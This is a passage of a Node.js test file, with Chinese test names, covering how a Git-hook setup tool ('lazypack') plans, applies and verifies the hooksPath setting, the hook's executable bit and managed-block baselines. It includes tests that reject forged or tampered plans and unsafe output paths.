  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { plan: produced } = plan(workspace, file, { readbackFile: rb.file });
  assert.equal(slotOf(produced, 'test').command, 'pnpm run test');
  assert.equal(slotOf(produced, 'test').commandSource, 'hook');
  assert.equal(slotOf(produced, 'type').command, 'pnpm run test');
});

test('plan --readback：本轮覆盖判断停用的槽，不因 Hook 历史命令静默恢复', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  workspace.judgments = workspace.judgments.map((judgment) =>
    judgment.kind === 'coverage' ? { ...judgment, value: { ...judgment.value, compliant: false } } : judgment
  );
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /槽 type：Hook 记录为已接线，但本轮覆盖判断停用了该命令/);
  assert.match(result.stderr, /槽 test：Hook 记录为已接线，但本轮覆盖判断停用了该命令/);
});

test('plan --readback：npm lint 不等价于 npm run lint，按冲突停下', (t) => {
  const workspace = makeWorkspace(t);
  writeHook(workspace, renderHook(workspace, { slotCommands: { lint: 'npm lint' } }));
  const { file } = scan(workspace);
  const rb = readback(workspace);

  const { result, plan: produced } = plan(workspace, file, { readbackFile: rb.file, expect: EXIT.ERROR });
  assert.equal(produced, null);
  assert.match(result.stderr, /槽 lint：Hook 记录命令「npm lint」/);
});

test('readback：wired 槽的命令为空或只有空白 → broken，零恢复值', (t) => {
  for (const command of ['', '   ']) {
    const workspace = makeBareWorkspace(t);
    writeHook(workspace, renderHook(workspace, { slotCommands: { format: command } }));

    const facts = readback(workspace).facts;
    const state = stateFactOf(facts);
    assert.equal(state.value.state, 'broken');
    assert.equal(state.value.diff.kind, 'slot-variables');
    assert.equal(typeof state.value.diff.line, 'number');
    assert.equal(slotFactsOf(facts).length, 0);
  }
});

test('readback：--out 指向目标仓文件的硬链接 → 退出 3，原文件不变', (t) => {
  const workspace = makeBareWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  const victim = path.join(workspace.repo, 'victim.txt');
  fs.writeFileSync(victim, 'do not touch\n', 'utf8');
  const alias = path.join(workspace.out, 'alias.json');
  fs.linkSync(victim, alias);

  helper(workspace, ['readback', '--cwd', workspace.repo, '--out', alias], { expect: EXIT.UNSAFE });
  assert.equal(fs.readFileSync(victim, 'utf8'), 'do not touch\n');
});

test('readback：不带 --out 时标准输出就是完整 JSON', (t) => {
  const workspace = makeBareWorkspace(t);
  writeHook(workspace, renderHook(workspace));

  const { result, facts } = readback(workspace, { out: null });
  assert.equal(result.stderr, '');
  assert.equal(facts.schema, 'lazypack-facts/1');
  assert.deepEqual(facts.covers, [7]);
  assert.equal(stateFactOf(facts).value.state, 'valid');
});

test('readback 不写目标仓：仓库字节不变，out 目录之外没有新文件', (t) => {
  const workspace = makeBareWorkspace(t);
  writeHook(workspace, renderHook(workspace));
  const beforeRepo = snapshotRepo(workspace);
  const beforeRoot = fs.readdirSync(workspace.root).sort();
  const beforeOut = fs.readdirSync(workspace.out).sort();

  const { file } = readback(workspace);
  assert.ok(fs.existsSync(file));
  assert.deepEqual(snapshotRepo(workspace), beforeRepo);
  assert.deepEqual(fs.readdirSync(workspace.out).sort(), [...beforeOut, 'readback.json'].sort());
  assert.deepEqual(fs.readdirSync(workspace.root).sort(), beforeRoot);
});

// ---------------------------------------------------------------------------
// 第 5 步第 8 项与最终核验：生效动作、verify 与验证结果文件（#113 迁移顺序第 4 项）
// ---------------------------------------------------------------------------

const IS_WINDOWS = process.platform === 'win32';
const HOOKS_CONFIG_FILE = path.join('.git', 'config');
const ACTIVATION_STATUS = Object.freeze({
  'managed-block-write': 'applied',
  'seed-copy-if-absent': 'present',
  'changelog-init-if-absent': 'present',
  'directory-create-if-absent': 'present',
  'git-config-set': 'set',
  'chmod-exec': 'executable'
});

function gitQuery(repo, args) {
  const child = spawnSync('git', ['-C', repo, ...args], { encoding: 'utf8', windowsHide: true });
  return { status: child.status, stdout: child.stdout, stderr: child.stderr };
}

function gitIn(repo, args) {
  const query = gitQuery(repo, args);
  assert.equal(query.status, 0, `git ${args.join(' ')} 失败：${query.stderr}`);
  return query.stdout;
}

/** 本地 core.hooksPath；未设置时为 null（git 退出 1）。 */
const localHooksPath = (ws) => {
  const query = gitQuery(ws.repo, ['config', '--local', '--get', 'core.hooksPath']);
  return query.status === 1 ? null : query.stdout.replace(/\r?\n$/, '');
};

/** 文件的字节摘要与修改时间：证明「先读后写」在值已正确时不碰 .git/config。 */
function fileMeta(file) {
  const stat = fs.statSync(file, { bigint: true });
  return { sha256: crypto.createHash('sha256').update(fs.readFileSync(file)).digest('hex'), mtimeNs: String(stat.mtimeNs) };
}

/** 出计划并写到 artifacts 下指定文件名，免得两次计划互相覆盖。 */
function planNamed(ws, factsFile, name) {
  const file = path.join(ws.out, name);
  helper(ws, ['plan', '--cwd', ws.repo, '--facts', factsFile, '--answers', ws.answers, '--out', file], { expect: EXIT.OK });
  return { file, plan: readJson(file) };
}

/** 按计划里受管目标的当前盘面取写前基线（managed_blocks.mjs snapshot），基线文件不覆盖。 */
function snapshotBaseline(ws, planned, tag) {
  const managedScript = path.join(ws.skill, 'scripts', 'managed_blocks.mjs');
  const filesJson = path.join(ws.out, `${tag}-files.json`);
  const baseline = path.join(ws.out, `${tag}-baseline.json`);
  fs.writeFileSync(filesJson, JSON.stringify(planned.actions.filter((a) => a.action === 'managed-block-write').map((a) => a.path)), 'utf8');
  const snap = spawnSync(process.execPath, [managedScript, 'snapshot', '--cwd', ws.repo, '--files-json', filesJson, '--out', baseline], { cwd: ws.repo, encoding: 'utf8' });
  assert.equal(snap.status, 0, snap.stderr);
  return baseline;
}

function execute(ws, planFile, planned, { baseline = null, executionOut = null, env = undefined, expect = EXIT.OK } = {}) {
  const args = ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp];
  if (baseline) args.push('--baseline', baseline);
  if (executionOut) args.push('--execution-out', executionOut);
  const result = helper(ws, args, { expect, env });
  return expect === EXIT.OK ? JSON.parse(result.stdout.trim().split(/\r?\n/).at(-1)) : result;
}

/** 运行 verify；默认把结果写到文件再读回，断言的是文件内容而不是标准输出。 */
function verify(ws, planFile, { baseline = null, execution = null, hookRun = null, env = undefined, out = path.join(ws.out, `result-${Math.random().toString(36).slice(2)}.json`), expect = EXIT.OK } = {}) {
  const args = ['verify', '--cwd', ws.repo, '--plan', planFile];
  if (baseline) args.push('--baseline', baseline);
  if (execution) args.push('--execution', execution);
  if (hookRun) args.push('--hook-run', hookRun);
  if (out) args.push('--out', out);
  const result = helper(ws, args, { expect, env });
  const report = out ? (fs.existsSync(out) ? readJson(out) : null) : JSON.parse(result.stdout);
  if (out && expect === EXIT.OK && !report) throw new Error(`verify 退出 0 但未写出结果文件：${out}`);
  return { result, report };
}

const hooksPathActionOf = (planned) => planned.actions.find((a) => a.action === 'git-config-set');
const chmodActionOf = (planned) => planned.actions.find((a) => a.action === 'chmod-exec');
const checkOf = (report, id) => report.checks.find((check) => check.id === id);
const actionOf = (report, action) => report.actions.find((entry) => entry.action === action);
const NOT_RUN = Object.freeze({ ran: false, reached: null, lines: [] });

test('生效动作：plan 先读后写列出 git-config-set（POSIX 再列 chmod-exec），execute 写入并读回，原样重跑零写入', (t) => {
  const ws = makeSetupWorkspace(t);
  assert.equal(localHooksPath(ws), null, '夹具起始时本地 core.hooksPath 未设置');
  const first = planNamed(ws, scan(ws).file, 'plan-1.json');
  const hooks = hooksPathActionOf(first.plan);
  assert.deepEqual(hooks, {
    action: 'git-config-set',
    path: '.githooks',
    key: 'core.hooksPath',
    value: '.githooks',
    scope: 'local',
    current: null,
    effectiveCurrent: null,
    effect: 'apply'
  });
  assert.equal(first.plan.covers.includes('hook-activation'), true);
  assert.equal(first.plan.actions.at(-1).action, IS_WINDOWS ? 'git-config-set' : 'chmod-exec', '生效动作排在最后');
  assert.ok(
    first.plan.actions.findIndex((a) => a.block === 'pre-commit-hook') < first.plan.actions.indexOf(hooks),
    'git-config-set 排在 Hook 写入之后'
  );
  assert.equal(first.plan.targetBaseline['.githooks'].exists, false, 'git-config-set 的 path 是 .githooks 目录，计入写前基线');
  const chmod = chmodActionOf(first.plan);
  if (IS_WINDOWS) {
    assert.equal(chmod, undefined, 'Windows 没有 POSIX 可执行位，不生成 chmod-exec');
  } else {
    assert.deepEqual(chmod, { action: 'chmod-exec', path: HOOK_REL, current: null, mode: '755', effect: 'apply' });
  }
  const rendered = helper(ws, ['render', '--plan', first.file], { expect: EXIT.OK }).stdout;
  assert.match(rendered, /- Git 本地配置 core\.hooksPath=\.githooks（当前 未设置，写入后读回核对）/);
  if (!IS_WINDOWS) {
    assert.match(rendered, /- 可执行位 \.githooks\/pre-commit（当前 文件尚不存在，chmod \+x 至 755 后读回核对）/);
  }

  const baseline = snapshotBaseline(ws, first.plan, 'pass-1');
  const execution = execute(ws, first.file, first.plan, { baseline });
  assert.equal(actionOf(execution, 'git-config-set').status, 'set');
  assert.equal(localHooksPath(ws), '.githooks', '写入后本地 core.hooksPath 指向 .githooks');
  if (!IS_WINDOWS) {
    assert.equal(actionOf(execution, 'chmod-exec').status, 'set');
    assert.equal(fs.statSync(hookFile(ws)).mode & 0o777, 0o755, '新建的 Hook 有可执行位');
  }

  // 原样重跑：新计划里生效动作都是 noop，render 空串，execute 记 already-set，
  // .git/config 的字节与修改时间都不变，工作树零改动。
  const configBefore = fileMeta(path.join(ws.repo, HOOKS_CONFIG_FILE));
  const treeBefore = snapshotRepo(ws);
  const second = planNamed(ws, scan(ws).file, 'plan-2.json');
  assert.equal(hooksPathActionOf(second.plan).effect, 'noop');
  assert.equal(hooksPathActionOf(second.plan).current, '.githooks');
  if (!IS_WINDOWS) {
    assert.equal(chmodActionOf(second.plan).effect, 'noop');
    assert.equal(chmodActionOf(second.plan).current, '755');
  }
  assert.equal(helper(ws, ['render', '--plan', second.file], { expect: EXIT.OK }).stdout, '', '生效动作与托管块全部 noop 时不出确认清单');
  const rerun = execute(ws, second.file, second.plan);
  assert.equal(actionOf(rerun, 'git-config-set').status, 'already-set');
  if (!IS_WINDOWS) assert.equal(actionOf(rerun, 'chmod-exec').status, 'already-set');
  assert.ok(rerun.actions.filter((a) => a.action === 'managed-block-write').every((a) => a.status === 'noop'));
  assert.deepEqual(fileMeta(path.join(ws.repo, HOOKS_CONFIG_FILE)), configBefore, '先读后写：值已正确时不重写 .git/config');
  assert.deepEqual(snapshotRepo(ws), treeBefore, '原样重跑不得改动目标仓任何字节');
});

test('core.hooksPath 已是 .githooks：计划为 noop、execute 不碰 .git/config；自定义值：plan 退出 1 不出计划；非 Git 目录：plan 退出 1', (t) => {
  const preset = makeSetupWorkspace(t);
  gitIn(preset.repo, ['config', '--local', 'core.hooksPath', '.githooks']);
  const configBefore = fileMeta(path.join(preset.repo, HOOKS_CONFIG_FILE));
  const { file, plan: planned } = planNamed(preset, scan(preset).file, 'plan.json');
  assert.equal(hooksPathActionOf(planned).effect, 'noop');
  assert.equal(hooksPathActionOf(planned).current, '.githooks');
  assert.match(
    helper(preset, ['render', '--plan', file], { expect: EXIT.OK }).stdout,
    /- Git 本地配置 core\.hooksPath=\.githooks（当前 「\.githooks」，已一致，不写入）/
  );
  const execution = execute(preset, file, planned);
  assert.equal(actionOf(execution, 'git-config-set').status, 'already-set');
  assert.deepEqual(fileMeta(path.join(preset.repo, HOOKS_CONFIG_FILE)), configBefore, 'noop 的生效动作不得重写 .git/config');

  const custom = makeSetupWorkspace(t);
  gitIn(custom.repo, ['config', '--local', 'core.hooksPath', '.husky']);
  const refused = plan(custom, scan(custom).file, { expect: EXIT.ERROR });
  assert.equal(refused.plan, null, '自定义 hooksPath 不出计划');
  assert.match(refused.result.stderr, /有效值已是「\.husky」，不是 \.githooks；不覆盖既有 Hook 路由/);
  assert.equal(localHooksPath(custom), '.husky', '既有配置原样保留');
  assert.equal(fs.existsSync(path.join(custom.repo, '.githooks')), false, '拒绝时零写入');

  const noGit = makeSetupWorkspace(t);
  fs.rmSync(path.join(noGit.repo, '.git'), { recursive: true, force: true });
  const errored = plan(noGit, scan(noGit).file, { expect: EXIT.ERROR });
  assert.match(errored.result.stderr, /无法确认 Git worktree 根：fatal: not a git repository/);
  assert.equal(errored.plan, null);
});

test('execute：出计划后 core.hooksPath 被改成第三值时在任何写入之前阻断；已是目标值时记 already-set', (t) => {
  const drifted = makeSetupWorkspace(t);
  const first = planNamed(drifted, scan(drifted).file, 'plan.json');
  gitIn(drifted.repo, ['config', '--local', 'core.hooksPath', '.husky']);
  const before = snapshotRepo(drifted);
  const blocked = helper(drifted, ['execute', '--cwd', drifted.repo, '--plan', first.file, '--approved-fp', first.plan.planFp], { expect: EXIT.ERROR });
  assert.match(blocked.stderr, /TARGET_BASELINE_DRIFT_BLOCKED: core\.hooksPath 自出计划后变了（直接本地值：出计划时 未设置，现在 「\.husky」；有效值：出计划时 未设置，现在 「\.husky」），不覆盖/);
  assert.deepEqual(snapshotRepo(drifted), before, '阻断发生在任何写入之前');
  assert.equal(fs.existsSync(path.join(drifted.repo, 'CODING_STANDARDS.md')), false);

  const converged = makeSetupWorkspace(t);
  const second = planNamed(converged, scan(converged).file, 'plan.json');
  gitIn(converged.repo, ['config', '--local', 'core.hooksPath', '.githooks']);
  assert.equal(actionOf(execute(converged, second.file, second.plan), 'git-config-set').status, 'already-set');
});

test('计划伪造防线：git-config-set 只许写本地 core.hooksPath=.githooks，chmod-exec 只许跟在 Hook 写入之后，render 与 execute 都拒', (t) => {
  const ws = makeSetupWorkspace(t);
  const { plan: planned } = planNamed(ws, scan(ws).file, 'plan.json');
  const resign = (obj) => {
    const { planFp: _old, ...rest } = obj;
    return { ...rest, planFp: independentDigest(rest) };
  };
  const hooksIndex = planned.actions.findIndex((a) => a.action === 'git-config-set');
  const cases = [
    { name: '别的键', mutate: (p) => { p.actions[hooksIndex].key = 'user.name'; }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { name: '别的值', mutate: (p) => { p.actions[hooksIndex].value = '.husky'; }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { name: '全局作用域', mutate: (p) => { p.actions[hooksIndex].scope = 'global'; }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { name: '当前值是自定义路径', mutate: (p) => { p.actions[hooksIndex].current = '.husky'; }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { name: 'chmod 别的路径', mutate: (p) => { p.actions.push({ action: 'chmod-exec', path: 'scripts/x.sh', mode: '755' }); }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { name: 'chmod 排在 Hook 写入之前', mutate: (p) => { p.actions.unshift({ action: 'chmod-exec', path: HOOK_REL, mode: '755' }); }, re: /PLAN_ACTION_INVALID: chmod-exec 必须排在/ },
    { name: 'git-config 排在 Hook 写入之前', mutate: (p) => { p.actions.unshift({ ...p.actions[hooksIndex] }); }, re: /PLAN_ACTION_INVALID: git-config-set 必须排在/ },
    { name: '重复的 chmod', mutate: (p) => {
      const target = chmodActionOf(p);
      const fallback = { action: 'chmod-exec', path: HOOK_REL, current: null, mode: '755', effect: 'apply' };
      p.actions.push(target ? { ...target } : fallback, target ? { ...target } : { ...fallback });
    }, re: /PLAN_ACTION_COLLISION/ },
    { name: 'mode 不是八进制', mutate: (p) => {
      const target = chmodActionOf(p);
      if (target) target.mode = 'rwxr-xr-x';
      else p.actions.push({ action: 'chmod-exec', path: HOOK_REL, mode: 'rwxr-xr-x' });
    }, re: /PLAN_ACTION_INVALID/ }
  ];
  for (const [i, item] of cases.entries()) {
    const forged = resign(JSON.parse(JSON.stringify(planned)));
    item.mutate(forged);
    const reForged = resign(forged);
    const file = path.join(ws.out, `forged-activation-${i}.json`);
    fs.writeFileSync(file, JSON.stringify(reForged), 'utf8');
    assert.match(helper(ws, ['render', '--plan', file], { expect: EXIT.ERROR }).stderr, item.re, item.name);
    assert.match(helper(ws, ['execute', '--cwd', ws.repo, '--plan', file, '--approved-fp', reForged.planFp], { expect: EXIT.ERROR }).stderr, item.re, item.name);
  }
  assert.equal(localHooksPath(ws), null, '伪造计划被拒后不写 Git 配置');
  assert.equal(fs.existsSync(path.join(ws.repo, '.githooks')), false, '伪造计划被拒后目标仓零写入');
});

test('可执行位（POSIX）：execute 后有执行位、verify 核对；被去掉后 verify 阻断，重新计划为 apply 并恢复', { skip: IS_WINDOWS ? 'Windows 没有 POSIX 可执行位' : false }, (t) => {
  const ws = makeSetupWorkspace(t);
  const first = planNamed(ws, scan(ws).file, 'plan-1.json');
  const baseline = snapshotBaseline(ws, first.plan, 'pass-1');
  execute(ws, first.file, first.plan, { baseline });
  assert.equal(fs.statSync(hookFile(ws)).mode & 0o777, 0o755);
  const sound = verify(ws, first.file, { baseline });
  assert.equal(actionOf(sound.report, 'chmod-exec').status, 'executable');
  assert.deepEqual(actionOf(sound.report, 'chmod-exec').evidence, { mode: '755' });
  assert.equal(checkOf(sound.report, 'hook-static').executableBit, 'verified');

  fs.chmodSync(hookFile(ws), 0o644);
  const outFile = path.join(ws.out, 'result.json');
  const broken = helper(ws, ['verify', '--cwd', ws.repo, '--plan', first.file, '--baseline', baseline, '--out', outFile], { expect: EXIT.ERROR });
  assert.match(broken.stderr, /核验未通过：outcome blocked/);
  const report = readJson(outFile);
  assert.equal(report.outcome, 'blocked');
  assert.equal(actionOf(report, 'chmod-exec').status, 'not-executable');
  assert.equal(actionOf(report, 'chmod-exec').ok, false);
  assert.equal(checkOf(report, 'hook-static').code, 'HOOK_NOT_EXECUTABLE');
  assert.equal(checkOf(report, 'hook-static').executableBit, 'failed');
  assert.equal(checkOf(report, 'managed-blocks').status, 'passed', '权限位不归托管块核验');

  const second = planNamed(ws, scan(ws).file, 'plan-2.json');
  assert.deepEqual(chmodActionOf(second.plan), { action: 'chmod-exec', path: HOOK_REL, current: '644', mode: '755', effect: 'apply' });
  assert.match(helper(ws, ['render', '--plan', second.file], { expect: EXIT.OK }).stdout, /- 可执行位 \.githooks\/pre-commit（当前 644，chmod \+x 至 755 后读回核对）/);
  assert.equal(actionOf(execute(ws, second.file, second.plan), 'chmod-exec').status, 'set');
  assert.equal(fs.statSync(hookFile(ws)).mode & 0o777, 0o755);
});

test('verify：验证结果文件 lazypack-result/1 的结构、三项核验与未运行原因；不带 --out 时标准输出同一份 JSON；--out 在目标仓内拒绝', (t) => {
  const ws = makeSetupWorkspace(t, { spaced: true });
  const { file, plan: planned } = planNamed(ws, scan(ws).file, 'plan.json');
  const baseline = snapshotBaseline(ws, planned, 'pass-1');
  execute(ws, file, planned, { baseline });
  const outFile = path.join(ws.out, 'result.json');
  const { result, report } = verify(ws, file, { baseline, out: outFile });
  assert.equal(result.status, EXIT.OK);
  assert.equal(result.stderr, '');
  assert.match(result.stdout, /核验完成：outcome partial（通过 2，失败 0，未验证 0，未运行 1）/);
  assert.equal(report.schema, 'lazypack-result/1');
  assert.equal(report.repoRoot, fs.realpathSync.native(ws.repo));
  assert.equal(report.planFp, planned.planFp);
  assert.equal(report.answersOrigin, 'interactive');
  assert.equal(report.outcome, 'partial', '静态就绪、运行时未验证');
  assert.equal(report.kept, null);

  assert.deepEqual(report.checks.map((check) => check.id), ['managed-blocks', 'hook-static', 'hook-runtime']);
  for (const check of report.checks) {
    assert.equal(check.cwd, report.repoRoot);
    assert.equal(check.expectExit, 0);
    assert.equal(typeof check.command, 'string');
  }
  const managedCount = planned.actions.filter((a) => a.action === 'managed-block-write').length;
  const blocks = checkOf(report, 'managed-blocks');
  assert.deepEqual(
    { ran: blocks.ran, exit: blocks.exit, status: blocks.status, files: blocks.files, failures: blocks.failures, timedOut: blocks.timedOut },
    { ran: true, exit: 0, status: 'passed', files: managedCount, failures: [], timedOut: false }
  );
  assert.equal(blocks.command, `node managed_blocks.mjs verify --cwd ${ws.repo} --baseline ${baseline}`, '命令记录必须保留含空格的实际仓路径与基线路径');
  const hookStatic = checkOf(report, 'hook-static');
  assert.deepEqual(
    { ran: hookStatic.ran, exit: hookStatic.exit, status: hookStatic.status, mode: hookStatic.mode, code: hookStatic.code, executableBit: hookStatic.executableBit },
    { ran: true, exit: 0, status: 'passed', mode: 'new', code: 'CONFIGURED_STATIC_ONLY', executableBit: IS_WINDOWS ? 'skipped-windows' : 'verified' }
  );
  assert.match(hookStatic.command, /--mode new$/);
  const hookRuntime = checkOf(report, 'hook-runtime');
  assert.deepEqual(
    { ran: hookRuntime.ran, exit: hookRuntime.exit, status: hookRuntime.status, blocking: hookRuntime.blocking, command: hookRuntime.command },
    { ran: false, exit: null, status: 'not-run', blocking: false, command: 'git hook run pre-commit' }
  );
  assert.match(hookRuntime.reason, /未实跑/);

  assert.deepEqual(
    report.actions.map((entry) => [entry.action, entry.path, entry.status, entry.ok]),
    planned.actions.map((entry) => [entry.action, entry.path, ACTIVATION_STATUS[entry.action], true])
  );
  assert.ok(
    report.actions.filter((entry) => entry.action === 'seed-copy-if-absent').every((entry) => entry.evidence.matchesSource === true)
  );
  const notRun = { ran: false, reached: null, lines: [] };
  assert.deepEqual(report.slots, [
    { slot: 'format', state: 'wired', command: "printf 'fmt'\nnext", provenance: 'wired:preset:recommended', runtime: notRun },
    { slot: 'lint', state: 'wired', command: 'printf lint', provenance: 'wired:preset:recommended', runtime: notRun },
    { slot: 'type', state: 'wired', command: 'npm test', provenance: 'wired:existing:pre-existing', runtime: notRun },
    { slot: 'test', state: 'wired', command: 'npm test', provenance: 'wired:existing:pre-existing', runtime: notRun }
  ]);

  const inline = verify(ws, file, { baseline, out: null });
  assert.equal(inline.result.stderr, '');
  assert.deepEqual(inline.report, report, '不带 --out 时标准输出就是同一份结果');
  const inside = path.join(ws.repo, 'result.json');
  helper(ws, ['verify', '--cwd', ws.repo, '--plan', file, '--baseline', baseline, '--out', inside], { expect: EXIT.UNSAFE });
  assert.equal(fs.existsSync(inside), false);
});

test('verify 检出基线漂移：块外字节或块内正文被改时 managed-blocks 失败、outcome blocked、退出 1，结果文件照常写出', (t) => {
  const ws = makeSetupWorkspace(t);
  const { file, plan: planned } = planNamed(ws, scan(ws).file, 'plan.json');
  const baseline = snapshotBaseline(ws, planned, 'pass-1');
  execute(ws, file, planned, { baseline });
  const outFile = path.join(ws.out, 'result.json');
  const run = () => {
    const result = helper(ws, ['verify', '--cwd', ws.repo, '--plan', file, '--baseline', baseline, '--out', outFile], { expect: EXIT.ERROR });
    return { result, report: readJson(outFile) };
  };

  // 块外：AGENTS.md 是 append 写入，在托管块之后追加一行。
  const agents = path.join(ws.repo, 'AGENTS.md');
  const agentsBefore = fs.readFileSync(agents);
  fs.appendFileSync(agents, '手改\n', 'utf8');
  let { result, report } = run();
  assert.equal(report.outcome, 'blocked');
  assert.equal(checkOf(report, 'managed-blocks').status, 'failed');
  assert.equal(checkOf(report, 'managed-blocks').exit, 4);
  assert.deepEqual(checkOf(report, 'managed-blocks').failures.map((failure) => [failure.path, failure.code]), [['AGENTS.md', 4]]);
  assert.equal(report.actions.find((entry) => entry.path === 'AGENTS.md').status, 'mismatch');
  assert.equal(checkOf(report, 'hook-static').status, 'passed', '托管块失败不影响其它核验各自记录');
  assert.match(result.stderr, /核验未通过：outcome blocked/);
  fs.writeFileSync(agents, agentsBefore);

  // 块内：在 CODING_STANDARDS.md 的托管块里插一行，header 的 fp 不再对得上。
  const standards = path.join(ws.repo, 'CODING_STANDARDS.md');
  const standardsBefore = fs.readFileSync(standards);
  fs.writeFileSync(standards, standardsBefore.toString('utf8').replace(/(<!-- lazypack:start[^\n]*\n)/, '$1手改\n'), 'utf8');
  ({ result, report } = run());
  assert.equal(report.outcome, 'blocked');
  assert.deepEqual(checkOf(report, 'managed-blocks').failures.map((failure) => failure.path), ['CODING_STANDARDS.md']);
  assert.equal(report.actions.find((entry) => entry.path === 'CODING_STANDARDS.md').status, 'mismatch');
  assert.equal(checkOf(report, 'managed-blocks').exit, 4);
  fs.writeFileSync(standards, standardsBefore);

  // 还原后通过；计划含托管块却没有基线：managed-blocks 未运行且阻断，退出 1。
  verify(ws, file, { baseline, out: outFile });
  const noBaseline = verify(ws, file, { out: outFile, expect: EXIT.ERROR });
  assert.equal(noBaseline.report.outcome, 'blocked');
  assert.equal(checkOf(noBaseline.report, 'managed-blocks').ran, false);
  assert.equal(checkOf(noBaseline.report, 'managed-blocks').blocking, true);
  assert.match(checkOf(noBaseline.report, 'managed-blocks').reason, /未提供写前基线/);

  // 基线不是这份计划写前采的那一份：拒绝核对，退出 1，不出结果文件。
  const foreign = snapshotBaseline(ws, planned, 'foreign');
  const never = path.join(ws.out, 'never.json');
  const mismatch = helper(ws, ['verify', '--cwd', ws.repo, '--plan', file, '--baseline', foreign, '--out', never], { expect: EXIT.ERROR });
  assert.match(mismatch.stderr, /基线的原始快照与计划的写前 targetBaseline 不一致/);
  assert.equal(fs.existsSync(never), false);
});

test('verify 的安全防线：强绑定目标仓与计划完整性，--hook-run 只接受 never 或 authorized', (t) => {
  const ws = makeSetupWorkspace(t);
  const { file, plan: planned } = planNamed(ws, scan(ws).file, 'plan.json');
  const other = makeSetupWorkspace(t);
  assert.match(helper(other, ['verify', '--cwd', other.repo, '--plan', file], { expect: EXIT.ERROR }).stderr, /PLAN_TARGET_BLOCKED/);

  const tampered = path.join(ws.out, 'tampered.json');
  fs.writeFileSync(tampered, JSON.stringify({ ...planned, answersOrigin: 'preset' }), 'utf8');
  assert.match(helper(ws, ['verify', '--cwd', ws.repo, '--plan', tampered], { expect: EXIT.ERROR }).stderr, /PLAN_INTEGRITY_BLOCKED/);

  assert.match(helper(ws, ['verify', '--cwd', ws.repo, '--plan', file, '--hook-run', 'yes'], { expect: EXIT.USAGE }).stderr, /--hook-run 只接受 never 或 authorized/);
  assert.equal(localHooksPath(ws), null, 'verify 只读，不写 Git 配置');
  assert.equal(fs.existsSync(path.join(ws.repo, '.githooks')), false, 'verify 只读，不写目标仓');
});

/** 四槽都用无害的 echo 当命令的预置配方，供 git hook run 实跑；test 可换成会失败的命令。 */
function echoPreset({ test = 'echo test-out' } = {}) {
  const slot = (command) => ({ state: 'wired', command, provenance: 'wired:preset:recommended' });
  return {
    id: 'ts-biome-vitest',
    version: '0.1.0',
    presetSrc: 'fixture',
    slots: { format: slot('echo format-out'), lint: slot('echo lint-out'), type: slot('echo type-out'), test: slot(test) }
  };
}

test('hook-runtime：默认不实跑（partial）；--hook-run authorized 经 git hook run 实跑并记录四槽证据（done）；门禁失败记调用已验证、门禁失败（blocked）', (t) => {
  const ws = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const { file, plan: planned } = planNamed(ws, scan(ws).file, 'plan-1.json');
  const baseline = snapshotBaseline(ws, planned, 'pass-1');
  execute(ws, file, planned, { baseline });

  const byDefault = verify(ws, file, { baseline });
  assert.equal(byDefault.report.outcome, 'partial');
  assert.match(checkOf(byDefault.report, 'hook-runtime').reason, /未实跑/);
  assert.ok(byDefault.report.slots.every((slot) => slot.runtime.ran === false));

  const authorized = verify(ws, file, { baseline, hookRun: 'authorized' });
  assert.equal(authorized.result.status, EXIT.OK);
  assert.equal(authorized.report.outcome, 'done');
  const runtime = checkOf(authorized.report, 'hook-runtime');
  assert.deepEqual(
    { ran: runtime.ran, exit: runtime.exit, status: runtime.status, invocation: runtime.invocation, gate: runtime.gate, timedOut: runtime.timedOut },
    { ran: true, exit: 0, status: 'passed', invocation: 'verified', gate: 'passed', timedOut: false }
  );
  assert.deepEqual(
    authorized.report.slots.map((slot) => [slot.slot, slot.runtime.ran, slot.runtime.reached]),
    SLOT_NAMES.map((slot) => [slot, true, true])
  );
  assert.ok(authorized.report.slots.find((slot) => slot.slot === 'format').runtime.lines.includes('[lazypack] Running format: echo format-out'));
  assert.ok(authorized.report.slots.every((slot) => slot.runtime.lines.some((line) => /\[lazypack\] \w+ check passed\./.test(line))));
  assert.ok(authorized.report.slots.every((slot) => slot.runtime.lines.every((line) => line.includes('[lazypack]'))), '只收 [lazypack] 行，不把命令自身输出当证据');
  // 篡改受管块外的 Hook 字节后，静态前置核验失败；即使请求授权实跑，也必须以 RUNTIME_PREREQUISITE_FAILED 阻止运行时。
  const hookBytes = fs.readFileSync(hookFile(ws));
  fs.writeFileSync(hookFile(ws), Buffer.concat([Buffer.from('#!/bin/sh\nexit 0\n'), hookBytes.subarray('#!/bin/sh\n'.length)]));
  const blindFile = path.join(ws.out, 'blind.json');
  helper(ws, ['verify', '--cwd', ws.repo, '--plan', file, '--baseline', baseline, '--hook-run', 'authorized', '--out', blindFile], { expect: EXIT.ERROR });
  const blind = readJson(blindFile);
  const blindRuntime = checkOf(blind, 'hook-runtime');
  assert.deepEqual(
    { ran: blindRuntime.ran, exit: blindRuntime.exit, status: blindRuntime.status, code: blindRuntime.code },
    { ran: false, exit: null, status: 'not-run', code: 'RUNTIME_PREREQUISITE_FAILED' }
  );
  assert.equal(blind.outcome, 'blocked', 'Hook 字节被改后，托管块与静态验收同时失败');
  fs.writeFileSync(hookFile(ws), hookBytes);

  // 触发条件不满足（原样重跑的全 noop 计划）：即使授权也不实跑。
  const rerun = planNamed(ws, scan(ws).file, 'plan-2.json');
  const baseline2 = snapshotBaseline(ws, rerun.plan, 'pass-2');
  const quiet = verify(ws, rerun.file, { baseline: baseline2, hookRun: 'authorized' });
  assert.equal(quiet.report.outcome, 'noop');
  assert.match(checkOf(quiet.report, 'hook-runtime').reason, /触发条件不满足/);

  // 门禁失败：test 槽返回非零。Git 调用了 Hook（有 [lazypack] 证据），但门禁检查失败。
  const failing = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset({ test: 'exit 3' }) } });
  const second = planNamed(failing, scan(failing).file, 'plan.json');
